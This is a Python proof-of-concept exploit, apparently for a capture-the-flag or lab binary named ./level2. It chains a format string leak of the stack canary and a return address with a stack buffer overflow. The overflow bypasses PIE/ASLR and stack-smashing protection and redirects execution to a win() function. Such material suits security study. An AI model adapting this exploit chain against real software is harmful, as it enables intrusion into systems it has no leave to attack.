"""PIE/ASLR and Stack Canary bypass proof-of-concept exploit for ./level2.

Launches the vulnerable ./level2 binary, exploits its format string
vulnerability to leak both the runtime stack canary and the saved return
address inside main(), computes the PIE base address alongside win() and a
ret gadget using static ELF offsets, and sends a stack buffer overflow payload
that preserves the canary while redirecting execution to win().
"""

import subprocess

# Static offsets relative to the compiled ./level2 ELF PIE base address
OFFSET_MAIN_NEXT_COMMAND = 0x1330  # Return address in main() immediately following the call to vuln()
OFFSET_WIN = 0x12f3                # Offset of win()
OFFSET_VULN_RET = 0x12f2           # Offset of the ret instruction in vuln() (stack-alignment gadget)


def find_base_win_vuln(leaked_addr):
    """Compute runtime PIE base, win(), and ret-gadget addresses from a leaked return address.

    Args:
        leaked_addr (str): Hexadecimal string of the leaked return address inside main().

    Returns:
        tuple[str, str, str]: A 3-tuple of 0x-prefixed hex strings:
            - base: Calculated runtime PIE base address of the executable.
            - win: Calculated runtime address of win().
            - vuln_ret: Calculated runtime address of the ret gadget in vuln().
    """
    base = f"{int(leaked_addr,16)-OFFSET_MAIN_NEXT_COMMAND:#x}"
    win = f"{int(leaked_addr,16)-OFFSET_MAIN_NEXT_COMMAND+OFFSET_WIN:#x}"
    vuln_ret = f"{int(leaked_addr,16)-OFFSET_MAIN_NEXT_COMMAND+OFFSET_VULN_RET:#x}"
    return base, win, vuln_ret 


def main():
    """Run ./level2, leak canary and code pointers via format string, and send the ret2win payload."""
    # Spawn the target binary with piped standard streams for two-stage interactive I/O
    proc = subprocess.Popen(["./level2"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

    # Stage 1: Send format string payload "%15$p %17$p\n" (hex-encoded) to leak the stack canary
    # (15th printf argument) and the saved return address into main() (17th printf argument)
    proc.stdin.write(b"\x25\x31\x35\x24\x70\x20\x25\x31\x37\x24\x70\n")
    proc.stdin.flush()

    # Parse the leaked stack canary and return address from stdout
    leaked_info = proc.stdout.readline().decode()
    leaked_canary = leaked_info.split()[0]
    leaked_addr = leaked_info.split()[1]
    print(f"Leaked canary: {leaked_canary}")
    print(f"Leaked address: {leaked_addr}")

    # Resolve runtime PIE base, win(), and ret gadget addresses from the leaked code pointer
    base_addr, win_addr, vuln_ret = find_base_win_vuln(leaked_addr)
    print(f"Base address: {base_addr}\nWin address: {win_addr}\nVuln ret address: {vuln_ret}")

    # Stage 2: Pad 72 bytes (9 * 8 bytes) to fill buf[64] plus stack padding up to the canary
    for _ in range(9):
        proc.stdin.write(b'\x00\x00\x00\x00\x00\x00\x00\x00')

    # Restore the leaked 8-byte stack canary intact to bypass Stack Smashing Protection (SSP)
    proc.stdin.write(int(leaked_canary, 16).to_bytes(8, byteorder='little'))

    # Overwrite the 8-byte saved frame pointer (RBP)
    proc.stdin.write(b'\x00\x00\x00\x00\x00\x00\x00\x00')

    # Overwrite the saved return address with a ret gadget to satisfy 16-byte x86-64 stack alignment
    proc.stdin.write(int(vuln_ret, 16).to_bytes(8, byteorder='little'))

    # Place the runtime address of win() next on the stack so the ret gadget jumps into it
    proc.stdin.write(int(win_addr, 16).to_bytes(8, byteorder='little')+b"\n")
    proc.stdin.flush()

    # Wait for process termination and display remaining output and exit status
    stdout_data, stderr_data = proc.communicate()
    print("STDOUT:", stdout_data.decode(errors="ignore"), end="")
    print("STDERR:", stderr_data.decode(errors="ignore"), end="")
    print("Return code:", proc.returncode)


if __name__=="__main__":
    main()